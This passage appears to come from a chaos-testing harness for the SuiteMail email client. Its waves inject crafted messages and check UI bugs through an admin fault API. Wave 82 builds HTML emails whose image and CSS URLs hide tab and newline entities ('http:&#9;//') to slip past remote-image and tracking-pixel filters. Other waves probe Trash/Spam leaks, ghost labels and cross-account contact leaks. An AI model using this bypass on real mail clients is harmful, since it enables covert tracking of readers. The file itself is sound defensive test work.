    staleComposerRestored: uiRes.staleComposerRestored,
  });

  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 82: WHATWG URL ASCII Tab/Newline (`&#9;`/`&#10;`) Injection Bypass in
 * `stripRemoteImages()` & `auditTrackingPixels()` across all 5 providers.
 *
 * Targets:
 * - `src/utils/imageBlocker.ts:54,56,129,135,141,147,153` (`stripRemoteImages` &
 *   `stripRemoteUrlFunctions` match literal `(?:https?:)?\/\/` without stripping
 *   WHATWG URL-ignored ASCII tab (`\t`), LF (`\n`), and CR (`\r`) characters per
 *   WHATWG URL Standard §4.3).
 * - `src/utils/trackingPixels.ts:47-48` (`auditTrackingPixels` matches literal
 *   `https?:\/\/`, so `<img width="1" height="1" src="http:&#9;//...">` evades
 *   1x1 tracking pixel removal).
 * - `src/components/composer/Composer.tsx:1224-1226` (renders quoted HTML via
 *   `stripRemoteImages(sanitizeHtml(quotedHtml))` in the main Electron window DOM
 *   with no iframe CSP, firing live HTTP GET beacons).
 */
async function runWave82UiAttrGtBeaconAndPixelBypass(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  console.log("[chaos-attacker] === Wave 82: Live UI WHATWG URL Tab/Newline Beacon & Tracking-Pixel Bypass ===");

  const providerKinds: Array<MailboxSpec["providerKind"]> = ["gmail", "imap", "proton", "ews", "msgraph"];
  const targets = providerKinds
    .map((kind) => manifest.mailboxes.find((m) => m.providerKind === kind))
    .filter((m): m is MailboxSpec => Boolean(m));

  const tag = Date.now().toString(36);
  const now = Date.now();

  const plans = targets.map((mb) => {
    const subject = `Wave82UrlTabLfBeacon-${mb.accountId}-${tag}`;
    const adminHostPort = ep.adminUrl.replace(/^http:\/\//i, "");
    const pixelUrl = `http:&#9;//${adminHostPort}/attr-gt-beacon/wave82-img-pixel-${mb.accountId}-${tag}.png`;
    const remoteUrl = `ht&#10;tp://${adminHostPort}/attr-gt-beacon/wave82-img-remote-${mb.accountId}-${tag}.png`;
    const cssUrl = `http:&#9;//${adminHostPort}/attr-gt-beacon/wave82-css-tab-${mb.accountId}-${tag}.png`;
    return { mb, subject, pixelUrl, remoteUrl, cssUrl };
  });

  // Phase 1: Deliver crafted HTML emails to INBOX across all 5 providers
  for (const plan of plans) {
    const { mb, subject, pixelUrl, remoteUrl, cssUrl } = plan;
    await safeAttack("wave82-ui-attr-gt-beacon", mb.accountId, `${mb.providerKind}-deliver-attr-gt-beacon`, async () => {
      const raw = buildMimeMessage({
        from: `UrlTabLf Tracker <w82-tracker@wave82.test>`,
        to: [mb.email],
        subject,
        date: new Date(now - 5_000),
        messageId: `<wave82-${mb.accountId}-${tag}@wave82.test>`,
        textBody: `Wave 82 WHATWG URL tab/newline beacon bypass probe for ${mb.accountId}.`,
        htmlBody: [
          `<html><body>`,
          `<p>Wave 82 WHATWG URL tab/newline beacon bypass probe for ${mb.accountId}.</p>`,
          `<img width="1" height="1" src="${pixelUrl}">`,
          `<img width="48" height="48" src="${remoteUrl}">`,
          `<div style="background-image: url('${cssUrl}'); width: 24px; height: 24px;">w82-css-tab</div>`,
          `</body></html>`,
        ].join(""),
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        mailbox: "INBOX",
        rawBase64: raw.toString("base64"),
      });
      return `subject=${subject}`;
    });
  }

  // Sync so SuiteMail ingests all 5 messages into SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 6000));
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 4000));

  // Phase 2: Open each email in Reading Pane (EmailRenderer), then Reply -> "Show quoted text" in Composer
  for (const plan of plans) {
    const { mb, subject } = plan;
    await safeAttack("wave82-ui-attr-gt-beacon", mb.accountId, `${mb.providerKind}-ui-attr-gt-beacon-probe`, async () => {
      const res = await adminFaultJson<{
        ok: boolean;
        error?: string;
        observation?: {
          readingPaneBlockedBannerShown: boolean;
          readingPaneUnstrippedImgSrcs: string[];
          quoteExpanded: boolean;
          composerUnstrippedImgSrcs: string[];
        };
      }>(ep.adminUrl, "/fault/ui-attr-gt-beacon-probe", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        subject,
      });
      const obs = res.observation;
      return `ok=${res.ok} banner=${obs?.readingPaneBlockedBannerShown ?? false} paneImgs=${obs?.readingPaneUnstrippedImgSrcs.length ?? 0} expanded=${obs?.quoteExpanded ?? false} composerImgs=${obs?.composerUnstrippedImgSrcs.length ?? 0}${res.error ? ` err=${res.error}` : ""}`;
    });
  }

  // Restore default active account cleanly
  const defaultEmail = manifest.mailboxes[0]?.email;
  if (defaultEmail) {
    await adminFaultJson<{ ok: boolean }>(ep.adminUrl, "/fault/ui-switch-account", { email: defaultEmail }).catch(
      () => undefined,
    );
  }
}

/**
 * Wave 83: Settings -> Mail Rules Manual Filter Preview & Retroactive Apply
 * ("Also apply to matching existing emails") Trash/Spam Leak & Folder-Move Resurrection.
 *
 * Targets:
 * - `src/services/filters/filterEngine.ts:getAffectedEmailsForFilter()` (lines 458-466)
 *   queries `FROM messages m WHERE m.account_id = $1 AND ...` without excluding threads
 *   labeled `TRASH` or `SPAM`.
 * - `src/components/settings/AiFilterSuggestModal.tsx` (manual mode) renders those leaked
 *   TRASH/SPAM messages in the preview list AND when "Also apply to matching existing emails"
 *   is checked, passes their threadIds into `applyFilterActionsToThreads()`.
 * - `src/services/filters/filterEngine.ts:applyFilterActionsToThreads()` (lines 551-583)
 *   then stars, marks read, and calls `addThreadLabel(accountId, threadId, newFolderId)`
 *   on those TRASH/SPAM threads — which on MS Graph / EWS invokes `moveToFolder()` and
 *   physically moves trashed & spam messages OUT of Deleted Items / Junk Email directly into
 *   the newly created user folder, resurrecting them into active mail!
 */
async function runWave83UiFilterPreviewAndRetroactiveTrashSpamLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const tag = Date.now();

  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const targets = [graphMb, gmailMb].filter((m): m is MailboxSpec => Boolean(m));
  if (targets.length === 0) return;

  for (const mb of targets) {
    const token = `WAVE83FILTER-${mb.accountId}-${tag}`;
    const inboxSubject = `Wave83 Legit Inbox ${token}`;
    const trashSubject = `Wave83 Trashed Item ${token}`;
    const spamSubject = `Wave83 Spam Item ${token}`;

    await safeAttack("wave83-filter-setup", mb.accountId, `${mb.providerKind}-inject-inbox-trash-spam`, async () => {
      const specs = [
        { subject: inboxSubject, from: `legit-w83@example.test`, msgId: `<w83-inbox-${mb.accountId}-${tag}@example.test>`, offset: 90_000 },
        { subject: trashSubject, from: `trash-w83@example.test`, msgId: `<w83-trash-${mb.accountId}-${tag}@example.test>`, offset: 60_000 },
        { subject: spamSubject, from: `spam-w83@example.test`, msgId: `<w83-spam-${mb.accountId}-${tag}@example.test>`, offset: 30_000 },
      ];
      for (const s of specs) {
        const raw = buildMimeMessage({
          from: `Wave83 Sender <${s.from}>`,
          to: [mb.email],
          subject: s.subject,
          date: new Date(tag - s.offset),
          messageId: s.msgId,
          textBody: `Wave 83 filter preview & retroactive apply body for ${s.subject}.`,
        });
        await adminFault(ep.adminUrl, "/fault/inject-raw", {
          providerKind: mb.providerKind,
          email: mb.email,
          mailbox: "INBOX",
          rawBase64: raw.toString("base64"),
        });
      }

      // Move trashSubject -> Trash and spamSubject -> Spam directly on the server
      if (mb.providerKind === "msgraph") {
        const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
        const listRes = (await (
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/inbox/messages?$top=100`, { headers: auth })
        ).json()) as { value?: Array<{ id: string; subject?: string }> };
        for (const msg of listRes.value ?? []) {
          if (msg.subject === trashSubject) {
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(msg.id)}/move`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ destinationId: "deleteditems" }),
            });
          } else if (msg.subject === spamSubject) {
            await fetch(`${ep.graphUrl}/v1.0/me/messages/${encodeURIComponent(msg.id)}/move`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ destinationId: "junkemail" }),
            });
          }
        }
      } else if (mb.providerKind === "gmail") {
        const auth = { Authorization: `Bearer ${mb.secret}`, "Content-Type": "application/json" };
        const listRes = (await (
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?maxResults=100`, { headers: auth })
        ).json()) as { messages?: Array<{ id: string }> };
        for (const item of listRes.messages ?? []) {
          const detail = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${encodeURIComponent(item.id)}?format=metadata`, { headers: auth })
          ).json()) as { id: string; payload?: { headers?: Array<{ name: string; value: string }> } };
          const subj = detail.payload?.headers?.find((h) => h.name.toLowerCase() === "subject")?.value ?? "";
          if (subj === trashSubject) {
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${encodeURIComponent(item.id)}/trash`, {
              method: "POST",
              headers: auth,
            });
          } else if (subj === spamSubject) {
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${encodeURIComponent(item.id)}/modify`, {
              method: "POST",
              headers: auth,
              body: JSON.stringify({ addLabelIds: ["SPAM"], removeLabelIds: ["INBOX"] }),
            });
          }
        }
      }

      return `injected inbox+trash+spam for ${token}`;
    });
  }

  // Sync so SuiteMail SQLite has INBOX, TRASH, and SPAM messages
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3500));

  for (const mb of targets) {
    const token = `WAVE83FILTER-${mb.accountId}-${tag}`;
    const newFolderName = `Wave83Routed_${mb.accountId}_${tag}`;
    const inboxSubject = `Wave83 Legit Inbox ${token}`;
    const trashSubject = `Wave83 Trashed Item ${token}`;
    const spamSubject = `Wave83 Spam Item ${token}`;

    await safeAttack("wave83-filter-preview-retroactive", mb.accountId, `${mb.providerKind}-ui-manual-filter-apply`, async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        error?: string;
        inboxInPreview: boolean;
        trashInPreview: boolean;
        spamInPreview: boolean;
        previewCountText: string | null;
        inboxStarredAfter: boolean;
        inboxReadAfter: boolean;
        trashStarredAfter: boolean;
        trashReadAfter: boolean;
        trashLabelsAfter: string[];
        spamStarredAfter: boolean;
        spamReadAfter: boolean;
        spamLabelsAfter: string[];
      }>(ep.adminUrl, "/fault/ui-filter-preview-retroactive-apply", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        token,
        newFolderName,
        inboxSubject,
        trashSubject,
        spamSubject,
      });

      // Trigger sync and check server-side folder/label state
      await adminFault(ep.adminUrl, "/fault/trigger-sync");
      await new Promise((r) => setTimeout(r, 2500));

      let serverTrashStillInTrash = false;
      let serverTrashInNewFolder = false;
      let serverSpamStillInSpam = false;
      let serverSpamInNewFolder = false;

      if (mb.providerKind === "msgraph") {
        const auth = { Authorization: `Bearer ${mb.secret}` };
        const trashRes = (await (
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/deleteditems/messages?$top=100`, { headers: auth })
        ).json()) as { value?: Array<{ subject?: string }> };
        serverTrashStillInTrash = (trashRes.value ?? []).some((m) => m.subject === trashSubject);

        const spamRes = (await (
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/junkemail/messages?$top=100`, { headers: auth })
        ).json()) as { value?: Array<{ subject?: string }> };
        serverSpamStillInSpam = (spamRes.value ?? []).some((m) => m.subject === spamSubject);

        const foldersRes = (await (
          await fetch(`${ep.graphUrl}/v1.0/me/mailFolders?$top=100`, { headers: auth })
        ).json()) as { value?: Array<{ id: string; displayName?: string }> };
        const newFolder = (foldersRes.value ?? []).find((f) => f.displayName === newFolderName);
        if (newFolder) {
          const newFolderMsgs = (await (
            await fetch(`${ep.graphUrl}/v1.0/me/mailFolders/${encodeURIComponent(newFolder.id)}/messages?$top=100`, { headers: auth })
          ).json()) as { value?: Array<{ subject?: string }> };
          serverTrashInNewFolder = (newFolderMsgs.value ?? []).some((m) => m.subject === trashSubject);
          serverSpamInNewFolder = (newFolderMsgs.value ?? []).some((m) => m.subject === spamSubject);
        }
      } else if (mb.providerKind === "gmail") {
        const auth = { Authorization: `Bearer ${mb.secret}` };
        const labelsRes = (await (
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/labels`, { headers: auth })
        ).json()) as { labels?: Array<{ id: string; name: string }> };
        const newLabelId = (labelsRes.labels ?? []).find((l) => l.name === newFolderName)?.id;

        const listRes = (await (
          await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?includeSpamTrash=true&maxResults=200`, { headers: auth })
        ).json()) as { messages?: Array<{ id: string }> };
        for (const item of listRes.messages ?? []) {
          const detail = (await (
            await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${encodeURIComponent(item.id)}?format=metadata`, { headers: auth })
          ).json()) as { labelIds?: string[]; payload?: { headers?: Array<{ name: string; value: string }> } };
          const subj = detail.payload?.headers?.find((h) => h.name.toLowerCase() === "subject")?.value ?? "";
          const labels = detail.labelIds ?? [];
          if (subj === trashSubject) {
            serverTrashStillInTrash = labels.includes("TRASH");
            serverTrashInNewFolder = Boolean(newLabelId && labels.includes(newLabelId));
          } else if (subj === spamSubject) {
            serverSpamStillInSpam = labels.includes("SPAM");
            serverSpamInNewFolder = Boolean(newLabelId && labels.includes(newLabelId));
          }
        }
      }

      await adminFault(ep.adminUrl, "/fault/record-ui-filter-preview-retroactive-apply", {
        accountId: mb.accountId,
        providerKind: mb.providerKind,
        email: mb.email,
        token,
        newFolderName,
        inboxSubject,
        trashSubject,
        spamSubject,
        ...uiRes,
        serverTrashStillInTrash,
        serverTrashInNewFolder,
        serverSpamStillInSpam,
        serverSpamInNewFolder,
      });

      return `ok=${uiRes.ok} preview(in=${uiRes.inboxInPreview},tr=${uiRes.trashInPreview},sp=${uiRes.spamInPreview}) serverTrash(inTrash=${serverTrashStillInTrash},inNew=${serverTrashInNewFolder}) serverSpam(inSpam=${serverSpamStillInSpam},inNew=${serverSpamInNewFolder})`;
    });
  }
}

/**
 * Wave 84: `MoveToFolderDialog` "Create & move" IMAP/Proton Ghost Label Corruption
 * (`folder-imap-label:*`) & Unified Mailbox Cross-Account `useLabelStore` Poisoning.
 *
 * Part A (IMAP & Proton):
 *   Injects a fresh INBOX message into IMAP and Proton, opens it in the real UI,
 *   opens ActionBar -> MoveToFolderDialog, types a brand-new label name, and clicks
 *   `+ Create "<name>"`. Exposes the bug where MoveToFolderDialog.tsx:240-243 passes
 *   `dest.folderPath ?? dest.id` (`imap-label:<name>`) into `moveThread()`, and
 *   `ImapSmtpProvider.moveToFolder()` (`imapSmtpProvider.ts:488-509`) runs
 *   `mapFolderToLabel()` on it, writing a non-existent ghost label
 *   `folder-imap-label:<name>` into SQLite `thread_labels` and the remote `.metadata`
 *   CRDT sidecar.
 *
 * Part B (Unified Mailbox "All Accounts"):
 *   Pins `activeAccountId` to Gmail (Account A), enters UnifiedMailbox ("All Accounts"),
 *   opens a fresh INBOX thread from MS Graph and EWS (Account B), opens MoveToFolderDialog,
 *   and clicks `+ Create "<name>"`. Exposes the cross-account state bug where
 *   `useLabelStore.createLabel(AccountB)` (`labelStore.ts:117/132/145`) unconditionally
 *   calls `get().loadLabels(AccountB)` without checking `accountId === activeAccountId`,
 *   overwriting global `useLabelStore` and leaking Account B's newly created label into
 *   Account A's Sidebar DOM!
 */
async function runWave84UiMoveToFolderCreateLabelAndImapGhost(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const seenProviders = new Set<string>();
  const targets = manifest.mailboxes.filter((m) => {
    if (seenProviders.has(m.providerKind)) return false;
    seenProviders.add(m.providerKind);
    return true;
  });

  const ts = Date.now();

  // --- Part A: IMAP & Proton MoveToFolderDialog "Create & move" ghost label corruption ---
  const imapTargets = targets.filter((m) => m.providerKind === "imap" || m.providerKind === "proton");
  const partAPlans: Array<{
    mb: (typeof imapTargets)[number];
    subject: string;
    labelName: string;
  }> = [];

  for (const mb of imapTargets) {
    const subject = `W84-IMAP-CREATEMOVE-${mb.providerKind.toUpperCase()}-${ts}`;
    const labelName = `W84Meta${mb.providerKind}${ts % 100000}`;
    const raw = [
      `From: Wave84 Sender <w84-sender-${mb.providerKind}@chaos.test>`,
      `To: ${mb.email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <w84-parta-${mb.providerKind}-${ts}@chaos.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 84 Part A IMAP/Proton MoveToFolderDialog Create & Move test for ${mb.accountId}.`,
    ].join("\r\n");

    await safeAttack("wave84-imap-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: Buffer.from(raw, "utf8").toString("base64"),
      });
    });
    partAPlans.push({ mb, subject, labelName });
  }

  // --- Part B: Unified Mailbox MoveToFolderDialog "Create & move" cross-account poisoning ---
  const activeMb = targets.find((m) => m.providerKind === "gmail") ?? targets[0];
  const unifiedTargets = activeMb
    ? targets.filter((m) => m.accountId !== activeMb.accountId && (m.providerKind === "msgraph" || m.providerKind === "ews"))
    : [];
  const partBPlans: Array<{
    mb: (typeof unifiedTargets)[number];
    subject: string;
    labelName: string;
  }> = [];

  for (const mb of unifiedTargets) {
    const subject = `W84-UNIFIED-CREATEMOVE-${mb.providerKind.toUpperCase()}-${ts}`;
    const labelName = `W84Uni${mb.providerKind}${ts % 100000}`;
    const raw = [
      `From: Wave84 Unified Sender <w84-uni-${mb.providerKind}@chaos.test>`,
      `To: ${mb.email}`,
      `Subject: ${subject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <w84-partb-${mb.providerKind}-${ts}@chaos.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 84 Part B Unified Mailbox MoveToFolderDialog Create & Move test for ${mb.accountId}.`,
    ].join("\r\n");

    await safeAttack("wave84-unified-inject", mb.accountId, `${mb.providerKind}-inject`, async () => {
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: mb.providerKind,
        email: mb.email,
        rawBase64: Buffer.from(raw, "utf8").toString("base64"),
      });
    });
    partBPlans.push({ mb, subject, labelName });
  }

  // Sync so all injected messages land in SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2500));

  // Execute Part A
  for (const plan of partAPlans) {
    await safeAttack("wave84-imap-create-move", plan.mb.accountId, `${plan.mb.providerKind}-create-move`, async () => {
      const uiRes = await adminFaultJson<{
        ok: boolean;
        threadId: string | null;
        threadLabelsAfter: string[];
        definedLabelIds: string[];
        ghostLabelsInSqlite: string[];
        error?: string;
      }>(ep.adminUrl, "/fault/ui-move-to-folder-create-label", {
        accountId: plan.mb.accountId,
        email: plan.mb.email,
        subject: plan.subject,
        labelName: plan.labelName,
      });

      await adminFault(ep.adminUrl, "/fault/record-ui-move-to-folder-create-label", {
        part: "imap-ghost",
        accountId: plan.mb.accountId,
        providerKind: plan.mb.providerKind,
        email: plan.mb.email,
        subject: plan.subject,
        labelName: plan.labelName,
        threadId: uiRes.threadId,
        ok: uiRes.ok,
        error: uiRes.error,
        threadLabelsAfter: uiRes.threadLabelsAfter,
        definedLabelIds: uiRes.definedLabelIds,
        ghostLabelsInSqlite: uiRes.ghostLabelsInSqlite,
      });

      return `ok=${uiRes.ok} labels=[${uiRes.threadLabelsAfter.join(",")}] ghosts=[${uiRes.ghostLabelsInSqlite.join(",")}]`;
    });
  }

  // Execute Part B
  if (activeMb) {
    for (const plan of partBPlans) {
      await safeAttack("wave84-unified-create-move", plan.mb.accountId, `${plan.mb.providerKind}-unified-create-move`, async () => {
        const uiRes = await adminFaultJson<{
          ok: boolean;
          threadId: string | null;
          threadLabelsAfter: string[];
          definedLabelIds: string[];
          ghostLabelsInSqlite: string[];
          leakedIntoActiveSidebarDuringAction: boolean;
          leakedIntoActiveSidebarAfterClose: boolean;
          activeSidebarSnippet: string | null;
          createdInWrongAccountDb: boolean;
          error?: string;
        }>(ep.adminUrl, "/fault/ui-unified-move-to-folder-create-label", {
          activeAccountId: activeMb.accountId,
          activeEmail: activeMb.email,
          targetAccountId: plan.mb.accountId,
          targetEmail: plan.mb.email,
          subject: plan.subject,
          labelName: plan.labelName,
        });

        await adminFault(ep.adminUrl, "/fault/record-ui-move-to-folder-create-label", {
          part: "unified-label-poison",
          accountId: plan.mb.accountId,
          providerKind: plan.mb.providerKind,
          email: plan.mb.email,
          activeAccountId: activeMb.accountId,
          activeEmail: activeMb.email,
          subject: plan.subject,
          labelName: plan.labelName,
          threadId: uiRes.threadId,
          ok: uiRes.ok,
          error: uiRes.error,
          threadLabelsAfter: uiRes.threadLabelsAfter,
          definedLabelIds: uiRes.definedLabelIds,
          ghostLabelsInSqlite: uiRes.ghostLabelsInSqlite,
          leakedIntoActiveSidebarDuringAction: uiRes.leakedIntoActiveSidebarDuringAction,
          leakedIntoActiveSidebarAfterClose: uiRes.leakedIntoActiveSidebarAfterClose,
          activeSidebarSnippet: uiRes.activeSidebarSnippet,
          createdInWrongAccountDb: uiRes.createdInWrongAccountDb,
        });

        return `ok=${uiRes.ok} leakedDuring=${uiRes.leakedIntoActiveSidebarDuringAction} leakedAfter=${uiRes.leakedIntoActiveSidebarAfterClose} wrongDb=${uiRes.createdInWrongAccountDb}`;
      });
    }
  }
}

/**
 * Wave 85: Live UI Cross-Account Contact Leaks in `ContactSidebar` ("Others at @domain")
 * and `Composer` Template Snippet Variable Expansion (`{{first_name}}` / `{{last_name}}`).
 *
 * Targets two unpatched cross-account leaks sharing the unscoped global `contacts` table:
 * - Part A: `ContactSidebar.tsx:110` calls `getContactsFromSameDomain(email)` without `accountId`,
 *   and `src/services/db/contacts.ts:350-369` queries `contacts` globally with no `account_id`
 *   filter — leaking Account A's private contacts at `@wave85corp.test` into Account B's sidebar.
 * - Part B: `Composer.tsx:155` calls `interpolateVariables()` without `accountId`, and
 *   `src/utils/templateVariables.ts:44` calls unscoped `getContactByEmail()`
 *   (`src/services/db/contacts.ts:208-215`) — silently injecting Account A's private contact
 *   display name into Account B's outgoing email when expanding a `/shortcut` template.
 */
async function runWave85UiCrossAccountContactAndTemplateExpansion(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const accountA = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const accountB = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!accountA || !accountB) return;

  const ts = Date.now();
  const domain = `wave85corp-${ts % 100000}.test`;
  const accountAExecFirstName = "SecretExec";
  const accountAExecLastName = `Alpha${ts % 10000}`;
  const accountAExecEmail = `exec-a-${ts % 10000}@${domain}`;
  const accountAExecSubject = `W85-A-EXEC-${ts}`;

  const accountBPeerEmail = `peer-b-${ts % 10000}@${domain}`;
  const accountBPeerSubject = `W85-B-PEER-${ts}`;

  const templateId = `w85-tmpl-${ts}`;
  const templateName = `Wave85 Greeting ${ts % 10000}`;
  const templateShortcut = "/greet85";
  const templateBodyHtml = "<p>Hello {{first_name}} {{last_name}},</p>";

  // Inject Account A's private executive email at @domain
  const rawA = [
    `From: ${accountAExecFirstName} ${accountAExecLastName} <${accountAExecEmail}>`,
    `To: ${accountA.email}`,
    `Subject: ${accountAExecSubject}`,
    `Date: ${new Date().toUTCString()}`,
    `Message-ID: <w85-a-exec-${ts}@${domain}>`,
    `MIME-Version: 1.0`,
    `Content-Type: text/plain; charset=UTF-8`,
    ``,
    `Account A private board memo from ${accountAExecFirstName} ${accountAExecLastName}.`,
  ].join("\r\n");

  await safeAttack("wave85-inject", accountA.accountId, `${accountA.providerKind}-inject-exec`, async () => {
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: accountA.providerKind,
      email: accountA.email,
      rawBase64: Buffer.from(rawA, "utf8").toString("base64"),
    });
  });

  // Inject Account B's public peer email at the same @domain
  const rawB = [
    `From: PublicPeer Beta85 <${accountBPeerEmail}>`,
    `To: ${accountB.email}`,
    `Subject: ${accountBPeerSubject}`,
    `Date: ${new Date().toUTCString()}`,
    `Message-ID: <w85-b-peer-${ts}@${domain}>`,
    `MIME-Version: 1.0`,
    `Content-Type: text/plain; charset=UTF-8`,
    ``,
    `Account B public vendor thread from PublicPeer Beta85.`,
  ].join("\r\n");

  await safeAttack("wave85-inject", accountB.accountId, `${accountB.providerKind}-inject-peer`, async () => {
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: accountB.providerKind,
      email: accountB.email,
      rawBase64: Buffer.from(rawB, "utf8").toString("base64"),
    });
  });

  // Trigger sync so both messages arrive in SQLite INBOX
  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 2500));

  await safeAttack("wave85-contact-expansion", accountB.accountId, "ui-cross-account-contact-and-template-leak", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      accountAContactPopulated: boolean;
      sameDomainSectionVisible: boolean;
      sameDomainLeakedEmail: boolean;
      sameDomainLeakedName: boolean;
      contactSidebarSnippet: string | null;
      snippetExpanded: boolean;
      composerBodyText: string | null;
      templateLeakedFirstName: boolean;
      templateLeakedLastName: boolean;
    }>(ep.adminUrl, "/fault/ui-wave85-contact-expansion", {
      accountAId: accountA.accountId,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBEmail: accountB.email,
      domain,
      accountAExecEmail,
      accountAExecFirstName,
      accountAExecLastName,
      accountAExecSubject,
      accountBPeerEmail,
      accountBPeerSubject,
      templateId,
      templateName,
      templateShortcut,
      templateBodyHtml,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave85-contact-expansion", {
      accountAId: accountA.accountId,
      accountAProviderKind: accountA.providerKind,
      accountAEmail: accountA.email,
      accountBId: accountB.accountId,
      accountBProviderKind: accountB.providerKind,
      accountBEmail: accountB.email,
      domain,
      accountAExecEmail,
      accountAExecFirstName,
      accountAExecLastName,
      accountBPeerEmail,
      templateShortcut,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      accountAContactPopulated: uiRes.accountAContactPopulated,
      sameDomainSectionVisible: uiRes.sameDomainSectionVisible,
      sameDomainLeakedEmail: uiRes.sameDomainLeakedEmail,
      sameDomainLeakedName: uiRes.sameDomainLeakedName,
      contactSidebarSnippet: uiRes.contactSidebarSnippet,
      snippetExpanded: uiRes.snippetExpanded,
      composerBodyText: uiRes.composerBodyText,
      templateLeakedFirstName: uiRes.templateLeakedFirstName,
      templateLeakedLastName: uiRes.templateLeakedLastName,
    });

    return `ok=${uiRes.ok} contactPopulated=${uiRes.accountAContactPopulated} sameDomainLeak=${uiRes.sameDomainLeakedEmail || uiRes.sameDomainLeakedName} snippetExpanded=${uiRes.snippetExpanded} templateLeak=${uiRes.templateLeakedFirstName || uiRes.templateLeakedLastName}`;
  });
}

/**
 * Wave 86: Global Keyboard Shortcut Bleedthrough Through Open Modals (`Composer` & `ShortcutsHelp`)
 * — Silent Background INBOX Trash, Archive & Irreversible Trash Permanent Delete.
 *
 * Targets `src/hooks/useKeyboardShortcuts.ts:95-207`:
 * - Part A (`gmail-1`): Open an INBOX thread, open the Composer modal (`[role="dialog"]`),
 *   focus a non-text dialog control, and press `Backspace`. Verifies the underlying INBOX
 *   thread is NOT silently trashed in the background.
 * - Part B1 (`graph-1`): Open an INBOX thread, press `?` to open `ShortcutsHelp` modal,
 *   and press `e`. Verifies the underlying INBOX thread is NOT silently archived.
 * - Part B2 (`graph-1`): Move a thread to Trash, open it in Trash view, press `?` to open
 *   `ShortcutsHelp` modal, and press `Backspace`. Verifies the underlying TRASH thread is
 *   NOT irreversibly permanently deleted via `permanentDeleteThread()`.
 */
async function runWave86UiModalShortcutBleedthrough(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  const graphMb = manifest.mailboxes.find((m) => m.accountId === "graph-1");
  if (!gmailMb || !graphMb) return;

  const composerVictimSubject = `Wave86ComposerBackdrop-${ts}`;
  const modalArchiveVictimSubject = `Wave86ModalArchiveVictim-${ts}`;
  const modalTrashVictimSubject = `Wave86ModalTrashVictim-${ts}`;

  await safeAttack("wave86-inject", gmailMb.accountId, "gmail-inject-composer-victim", async () => {
    const raw = buildMimeMessage({
      from: `VIP Sender <vip-wave86-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: composerVictimSubject,
      date: new Date(Date.now() - 2_000),
      messageId: `<wave86-composer-victim-${ts}@example.test>`,
      textBody: "Important inbox message that must NOT be trashed when pressing Backspace inside Composer.",
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: raw.toString("base64"),
    });
    return `subject=${composerVictimSubject}`;
  });

  await safeAttack("wave86-inject", graphMb.accountId, "msgraph-inject-modal-victims", async () => {
    const rawArchive = buildMimeMessage({
      from: `Ops Alert <ops-wave86-${ts}@example.test>`,
      to: [graphMb.email],
      subject: modalArchiveVictimSubject,
      date: new Date(Date.now() - 1_500),
      messageId: `<wave86-modal-archive-${ts}@example.test>`,
      textBody: "Inbox message that must NOT be archived when pressing 'e' inside ShortcutsHelp modal.",
    });
